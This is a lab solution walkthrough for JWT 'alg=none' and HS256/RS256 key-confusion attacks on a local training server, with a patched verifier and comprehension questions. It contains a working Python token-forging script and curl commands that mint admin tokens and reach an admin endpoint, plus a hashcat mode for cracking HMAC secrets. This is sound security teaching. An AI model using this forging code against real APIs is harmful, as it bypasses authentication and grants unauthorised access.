# Solution — Lab 09.1 JWT: `alg=none` and HS256/RS256 key confusion

> **Spoiler warning.** This is the complete answer. Try the two hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 45–60 minutes.
> **Where to run it:** Linux, macOS, or `make lab-shell`. Every command runs from the lab directory:
> `cd modules/09-authn-authz/labs/jwt-alg-confusion`. The server needs the `cryptography` package, installed into a lab-local venv (`.venv/`). The forging scripts below use only the Python standard library.

---

## 1. The bug in one paragraph

`vulnerable/server.py` has a generic `verify(token, key)` function that reads `alg` **from the token's own header** and dispatches on it (lines in `verify()` marked `# BUG`). An attacker controls that header. If they say `"alg": "none"`, the function returns the payload without checking any signature. If they say `"alg": "HS256"`, the function computes an HMAC using `key` as the secret, and `key` is the server's RSA **public** key PEM, which the server hands out at `/.well-known/jwks.pem`. So the attacker can compute a valid HMAC themselves. Either way they can write `"role": "admin"` into the payload and reach `/admin`. On top of that, the RS256 branch never checks `exp`, `iss` or `aud`.

## 2. Background you need

A JWT (JWS compact form) is three base64url strings joined by dots. The signature covers the first two segments **as encoded**:

```
 base64url(header)        .  base64url(payload)                         .  base64url(signature)
 {"alg":"RS256",...}          {"sub":"alice","role":"user","exp":...}       Sign(key, "<seg1>.<seg2>")
```

- **RS256** = RSA signature. The server signs with its *private* key; anyone verifies with the *public* key. Publishing the public key is normal and safe.
- **HS256** = HMAC-SHA256. The *same* secret both creates and checks the tag. Whoever knows the secret can mint tokens.
- **none** = "unsecured JWT", no signature at all. Meant for contexts where integrity is provided elsewhere; it should never be accepted by an API.

The confusion: if a verifier lets the token pick HS256 and then uses "the key it has" (the public PEM) as the HMAC secret, the public key has become a *signing* secret, and it's public. Read the module README [section 3](../../README.md#3-jwt-internals-and-attacks), especially 3.1 (the correct verification order) and 3.2 (a) and (b).

## 3. Step-by-step walkthrough

### Step 1 — Create the venv and start the vulnerable server

```bash
# dir: modules/09-authn-authz/labs/jwt-alg-confusion
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
.venv/bin/python vulnerable/server.py 19091 &
PID=$!
```

`pip` prints its usual install log (if `test.sh` already ran, the venv exists and you can skip the first line). The server prints nothing. It generates a fresh 2048-bit RSA key pair every time it starts, so tokens from a previous run won't verify.

### Step 2 — Log in and decode the token (LAB step 1)

```bash
TOKEN=$(curl -s -X POST localhost:19091/login -d 'user=alice&password=alice-pw' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
echo "$TOKEN"
echo $TOKEN | cut -d. -f1,2 | tr '.' '\n' | while read s; do echo "$s==" | base64 -d 2>/dev/null; echo; done
```

Real output (signature shortened):

```
eyJhbGciOiAiUlMyNTYiLCAidHlwIjogIkpXVCIsICJraWQiOiAiazEifQ.eyJzdWIiOiAiYWxpY2UiLCAicm9sZSI6ICJ1c2VyIiwg...fQ.2a3yI8BCDVKJESzSADGm5HJuJ8_udTnB...7_39oA
{"alg": "RS256", "typ": "JWT", "kid": "k1"}
{"sub": "alice", "role": "user", "iss": "https://auth.bank.example", "aud": "bank-api", "iat": 1798057331, "exp": 1798058231}
```

**What it means:** the header says RS256 with key id `k1`. The payload is **not encrypted**, just encoded; anyone can read it. alice is `role: user`. The `"$s=="` trick re-adds padding so `base64 -d` accepts it (base64url also uses `-` and `_`; if a segment contains them, `base64 -d` may print garbage, which is harmless here).

Confirm that a real token is not enough for `/admin`:

```bash
curl -s localhost:19091/admin -H "Authorization: Bearer $TOKEN"
```

```
{"error": "admins only", "you": "alice"}
```

The signature verified, then the role check said 403. Good: we need a token that *says* admin and still passes `verify()`.

### Step 3 — A tiny forging script

Save this as `/tmp/forge.py` (outside the lab directory, so you don't change the lab). It builds both forged tokens:

```python
import base64, json, hmac, hashlib, sys, time
def b64url(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
mode = sys.argv[1]
claims = {"sub": "alice", "role": "admin", "exp": int(time.time()) + 3600}
payload = b64url(json.dumps(claims).encode())
if mode == "none":
    print(b64url(json.dumps({"alg": "none", "typ": "JWT", "kid": "k1"}).encode()) + "." + payload + ".")
else:
    pem = open(sys.argv[2], "rb").read()          # the EXACT bytes the server serves
    si = b64url(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "k1"}).encode()) + "." + payload
    print(si + "." + b64url(hmac.new(pem, si.encode(), hashlib.sha256).digest()))
```

### Step 4 — Attack 1: `alg: none` (LAB step 2)

```bash
NONE=$(python3 /tmp/forge.py none); echo "$NONE"
curl -s localhost:19091/admin -H "Authorization: Bearer $NONE"
```

```
eyJhbGciOiAibm9uZSIsICJ0eXAiOiAiSldUIiwgImtpZCI6ICJrMSJ9.eyJzdWIiOiAiYWxpY2UiLCAicm9sZSI6ICJhZG1pbiIsICJleHAiOiAxNzk4MDYwOTMxfQ.
{"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
```

**What it means:** note the trailing `.` and empty third segment. Under the hood:

```
verify(token, PUBLIC_PEM)
   alg = header.get("alg")        -> "none"        (attacker's choice)
   if alg.lower() == "none":
       return payload              -> {"role": "admin", ...}   no crypto at all
```

`.lower()` makes the check case-insensitive, so `None` and `NONE` work too; the exploit tries all three because real-world denylists often compared case-sensitively.

What if the header has no `alg` at all? The vulnerable verifier rejects it cleanly with a 401, like any other malformed token:

```bash
NOALG=$(python3 -c 'import base64,json;e=lambda o:base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode();print(e({"typ":"JWT"})+"."+e({"sub":"alice","role":"admin"})+".")')
curl -s -w ' %{http_code}\n' localhost:19091/admin -H "Authorization: Bearer $NOALG"
```

```
{"error": "invalid token: ValueError"} 401
```

`verify()` checks that the header and payload are JSON objects and that `alg` is a string before dispatching on it, and raises `ValueError` otherwise. That is a robustness check, not a fix: the attacker still picks the algorithm. (Earlier versions of this lab called `alg.lower()` on `None` here, which raised an uncaught `AttributeError` and dropped the connection with no response. An unhandled exception in an auth path is worth avoiding even when it fails closed: it turns into 500s, noisy logs and, in some frameworks, stack traces sent to the client.)

### Step 5 — Attack 2: HS256 with the public key as the HMAC secret (LAB step 3)

Download the public key exactly as served, and check how it ends:

```bash
curl -s localhost:19091/.well-known/jwks.pem > /tmp/pub.pem
cat /tmp/pub.pem
tail -c 3 /tmp/pub.pem | od -c
```

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA6bn5UkWkuHo7K1Nb6zVZ
...
RwIDAQAB
-----END PUBLIC KEY-----
0000000   -   -  \n
0000003
```

The file ends with a newline (`\n`). That byte matters. Now forge and send:

```bash
HS=$(python3 /tmp/forge.py hs /tmp/pub.pem); echo "$HS"
curl -s localhost:19091/admin -H "Authorization: Bearer $HS"
```

```
eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCIsICJraWQiOiAiazEifQ.eyJzdWIiOiAiYWxpY2UiLCAicm9sZSI6ICJhZG1pbiIsICJleHAiOiAxNzk4MDYwOTMxfQ.-IbqcK1aKvuY0YaZS8dww6CNrg8O5y9UtQyS4q_uvm4
{"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
```

**Why the server accepts it:**

```
 attacker                                        server: verify(token, key=PUBLIC_PEM)
 --------                                        -------------------------------------
 pem = GET /.well-known/jwks.pem                 alg = "HS256"  (from token header)
 tag = HMAC_SHA256(pem, "<h>.<p>")    ──────►    expected = HMAC_SHA256(PUBLIC_PEM, "<h>.<p>")
                                                 compare_digest(expected, tag)  -> True
```

Both sides used the same bytes as the HMAC key. The server meant `key` to be an RSA verification key, but the HS256 branch treated it as a shared secret.

**Prove the "exact bytes" point (Hint 1).** Strip the trailing newline and try again:

```bash
printf '%s' "$(cat /tmp/pub.pem)" > /tmp/pub-nonl.pem
wc -c /tmp/pub.pem /tmp/pub-nonl.pem
HS=$(python3 /tmp/forge.py hs /tmp/pub-nonl.pem)
curl -s localhost:19091/admin -H "Authorization: Bearer $HS"
```

```
451 /tmp/pub.pem
450 /tmp/pub-nonl.pem
901 total
{"error": "invalid token: ValueError"}
```

One byte different → completely different HMAC → rejected. Real attackers try several serializations (with/without newline, DER, JWK JSON) until one matches.

### Step 6 — Run the provided exploit, then stop the server

```bash
.venv/bin/python exploit/exploit.py 19091; echo "exit code: $?"
kill $PID
```

```
[*] legit token header={'alg': 'RS256', 'typ': 'JWT', 'kid': 'k1'} claims={'sub': 'alice', 'role': 'user', 'iss': 'https://auth.bank.example', 'aud': 'bank-api', 'iat': 1798057331, 'exp': 1798058231}
[+] alg='none'  -> 200 {"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
[+] HS256 w/ public PEM as secret -> 200 {"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
EXPLOIT SUCCEEDED via: alg=none, HS256/RS256 key confusion
exit code: 0
```

### Step 7 — Same attacks against the patched server (LAB step 4)

```bash
.venv/bin/python patched/server.py 19091 &
PID=$!
curl -s localhost:19091/.well-known/jwks.pem > /tmp/pub.pem      # new key pair, so re-download
NONE=$(python3 /tmp/forge.py none); curl -s localhost:19091/admin -H "Authorization: Bearer $NONE"; echo
HS=$(python3 /tmp/forge.py hs /tmp/pub.pem); curl -s localhost:19091/admin -H "Authorization: Bearer $HS"; echo
```

```
{"error": "invalid token: alg 'none' not allowed"}
{"error": "invalid token: alg 'HS256' not allowed"}
```

Both are rejected *before any cryptography runs*. And a real token whose payload we edit (keeping the original RS256 signature) fails the signature check:

```bash
TOKEN=$(curl -s -X POST localhost:19091/login -d 'user=alice&password=alice-pw' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
H=$(echo $TOKEN | cut -d. -f1); SIG=$(echo $TOKEN | cut -d. -f3)
P=$(python3 -c "import base64,json;print(base64.urlsafe_b64encode(json.dumps({'sub':'alice','role':'admin'}).encode()).rstrip(b'=').decode())")
curl -s localhost:19091/admin -H "Authorization: Bearer $H.$P.$SIG"; echo
curl -s localhost:19091/admin -H "Authorization: Bearer $TOKEN"; echo
kill $PID
```

```
{"error": "invalid token: bad signature"}
{"error": "admins only", "you": "alice"}
```

The honest token still works (403 because alice is not an admin), which is exactly what the `--legit` check in `test.sh` asserts.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
real = json.loads(body)["token"]
h, p, _ = real.split(".")
claims = json.loads(b64url_dec(p))
claims.update(role="admin", exp=int(time.time()) + 3600)
payload = b64url(json.dumps(claims).encode())
```
Log in normally, decode our own payload, flip `role` to `admin`, push `exp` an hour out, and re-encode. Keeping `iss`/`aud` from the real token means the forged token would also pass claim checks if those were the only defence.

```python
for alg in ("none", "None", "NONE"):
    tok = f"{b64url(json.dumps({'alg': alg, 'typ': 'JWT', 'kid': 'k1'}).encode())}.{payload}."
```
Attack 1. Header with `alg: none`, our payload, and an **empty** signature segment (the string ends in `.`). Case variants defeat naive `if alg == "none"` denylists.

```python
_, pem = req(port, "/.well-known/jwks.pem")
header = b64url(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "k1"}).encode())
signing_input = f"{header}.{payload}".encode()
sig = b64url(hmac.new(pem.encode(), signing_input, hashlib.sha256).digest())
```
Attack 2. Fetch the public key; `pem` is the response body exactly as sent (including the final newline). The signing input is the two *encoded* segments joined by `.`, which is what the server will recompute. HMAC it with the PEM as the secret.

```python
if won:
    print(f"EXPLOIT SUCCEEDED via: {', '.join(won)}")
    sys.exit(0)
```
Exit 0 if either forged token reached `/admin` with a 200.

## 5. The fix, explained

Side by side, the heart of `verify()`:

```
VULNERABLE                                          PATCHED
----------                                          -------
def verify(token, key: bytes):                      def verify(token):
  h, p, s = token.split(".")                          parts = token.split("."); if len != 3: reject
  header = json.loads(...)                            strict base64url + must decode to JSON objects
                                                      entry = KEYS.get(header.get("kid"))   # fixed map
                                                      if entry is None: reject "unknown kid"
  alg = header.get("alg")      # attacker picks       expected_alg, key = entry             # server picks
  if alg.lower()=="none": return payload              if header.get("alg") != expected_alg: reject
  if alg=="HS256": hmac(key=PEM ...)                  (no HMAC branch exists at all)
  if alg=="RS256":                                    key.verify(sig, si, PKCS1v15(), SHA256())
     load_pem_public_key(key).verify(...)               # key is an RSAPublicKey object
  return payload            # no claim checks         exp (+30 s leeway), nbf, iss == ISSUER,
                                                      AUDIENCE in aud
                                                      return payload
```

with the registry:

```python
KEYS = {"k1": ("RS256", PUBLIC_KEY)}          # kid -> (expected alg, typed key object)
```

Why each change closes the hole:

1. **The server pins the algorithm.** The `alg` in the header is only compared against the registered value; it never selects code. `none`, `None`, `HS256` and anything else fail one string comparison.
2. **Typed keys.** `PUBLIC_KEY` is an `RSAPublicKey` object, not a byte string. There is no HMAC branch, and you couldn't pass this object to `hmac.new` anyway. The confusion is impossible by construction, not just by an `if`.
3. **`kid` is a dictionary key, not a path or query.** An unknown `kid` is rejected; it's never used to build a filename or SQL (that would be `kid` injection, a different bug).
4. **Claim validation.** `exp` is *required* (missing `exp` is rejected), `nbf` honoured, `iss` and `aud` must match. This stops replay of expired tokens and tokens minted for a different service or by a different issuer.
5. **Strict parsing.** Exactly three segments, only base64url characters, JSON objects only. Malformed input raises `TokenError` → clean 401, never a crash.

**What it still does NOT cover:**
- **Token theft.** A JWT is a bearer token; whoever holds it is alice until `exp`. Mitigate with short lifetimes, DPoP or mTLS sender-binding, refresh-token rotation.
- **Revocation** before `exp` (needs a denylist on `jti` or short-lived tokens).
- **`jku` / `x5u` / embedded `jwk`** headers. This verifier ignores them (good), but a "convenience" change that fetched keys from them would reopen the hole.
- **Weak HMAC secrets** if you ever switch to HS256 (brute-forceable offline, `hashcat -m 16500`).
- In real code, don't hand-roll this. Use a library and pass the algorithm explicitly, e.g. PyJWT `jwt.decode(tok, key, algorithms=["RS256"], audience=..., issuer=...)`.

## 6. Verify

```bash
# dir: modules/09-authn-authz/labs/jwt-alg-confusion
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[*] legit token header={'alg': 'RS256', 'typ': 'JWT', 'kid': 'k1'} claims={'sub': 'alice', 'role': 'user', 'iss': 'https://auth.bank.example', 'aud': 'bank-api', 'iat': 1798057344, 'exp': 1798058244}
[+] alg='none'  -> 200 {"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
[+] HS256 w/ public PEM as secret -> 200 {"secret": "FLAG{never_let_the_token_pick_the_algorithm}"}
EXPLOIT SUCCEEDED via: alg=none, HS256/RS256 key confusion
== exploit vs patched ==
[*] legit token header={'alg': 'RS256', 'typ': 'JWT', 'kid': 'k1'} claims={'sub': 'alice', 'role': 'user', 'iss': 'https://auth.bank.example', 'aud': 'bank-api', 'iat': 1798057344, 'nbf': 1798057344, 'exp': 1798058244}
[-] alg='none'  -> 401 {"error": "invalid token: alg 'none' not allowed"}
[-] alg='None'  -> 401 {"error": "invalid token: alg 'None' not allowed"}
[-] alg='NONE'  -> 401 {"error": "invalid token: alg 'NONE' not allowed"}
[-] HS256 w/ public PEM as secret -> 401 {"error": "invalid token: alg 'HS256' not allowed"}
EXPLOIT FAILED
== functional check vs patched ==
real user token -> 403 {"error": "admins only", "you": "alice"}
PASS: exploit succeeds on vulnerable, fails on patched
```

Notice that the patched server's tokens also carry `nbf`. `test.sh` creates `.venv` on first run if it doesn't exist.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `ModuleNotFoundError: No module named 'cryptography'` | You ran the server with system `python3`. | Use `.venv/bin/python vulnerable/server.py 19091`, or run `bash test.sh` once to create the venv. |
| HS256 forgery returns `{"error": "invalid token: ValueError"}` | Your HMAC key isn't byte-identical to the served PEM (lost trailing newline, CRLF, copied from a terminal). | Save it with `curl -s ... > /tmp/pub.pem` and read the file in binary mode (`open(..., "rb")`). |
| Forgery worked earlier, now fails | You restarted the server: it generates a **new** key pair each start. | Re-download `/.well-known/jwks.pem` after every restart. |
| `invalid token: KeyError` or a decoding error | Token has the wrong number of segments, or you forgot the trailing `.` on the `none` token. | `alg=none` tokens are `header.payload.` (three segments, last empty). |
| `invalid token: ValueError` for a token you built by hand | The header has no `alg` string, or the header/payload isn't a JSON object. | Put `"alg"` in the header and encode JSON objects (`{...}`), not arrays or strings. |
| `base64 -d` prints garbage when decoding | base64url uses `-`/`_` and no padding; plain `base64` doesn't. | Decode in Python: `base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))`. |
| `Address already in use` | Earlier server still running on 19091. | `kill $PID` (or find it with `ps aux \| grep server.py`). |
| Your own patched verifier rejects the *legit* token | You check the signature over re-serialized JSON instead of the original encoded segments, or `aud` comparison is wrong. | Verify over `f"{h_b64}.{p_b64}"` exactly as received; `aud` may be a string or a list. |

## 8. Check your understanding

1. Why is it safe for the server to publish its RSA public key, but fatal once the HS256 branch exists?
<details><summary>Answer</summary>
With RS256, the public key can only *verify*; producing a signature needs the private key. HMAC is symmetric: the same key creates and checks tags. If the verifier will use the public PEM as an HMAC key, the public PEM has become a signing secret, and everyone has it.
</details>

2. The vulnerable code uses `hmac.compare_digest`, a constant-time comparison. Why doesn't that help?
<details><summary>Answer</summary>
Constant-time comparison defends against timing attacks that guess a tag byte by byte. Here the attacker doesn't need to guess: they compute the correct tag directly because they know the key. The bug is in *which key and algorithm* are used, not in how the tags are compared.
</details>

3. A teammate "fixes" the bug with `if alg == "none": reject`. What's still wrong?
<details><summary>Answer</summary>
Case variants (`None`, `NONE`) may slip past, and more importantly the HS256 key-confusion branch is untouched. A denylist of bad algorithms is the wrong shape; the server must allowlist exactly one algorithm per key and use a typed key object.
</details>

4. Why does the patched verifier reject a token with no `exp`, rather than treating it as "never expires"?
<details><summary>Answer</summary>
Fail closed. A token without `exp` would be valid forever if stolen. Requiring the claim means any token the issuer forgot to scope (or that an attacker crafted) is rejected.
</details>

5. What is `aud` for, and what attack does checking it prevent?
<details><summary>Answer</summary>
`aud` names the service the token was issued for. Without the check, a token minted for service A (maybe a low-trust service, or one an attacker controls a client for) is accepted by service B. Checking `aud` contains "bank-api" stops this cross-service replay (a confused-deputy pattern).
</details>
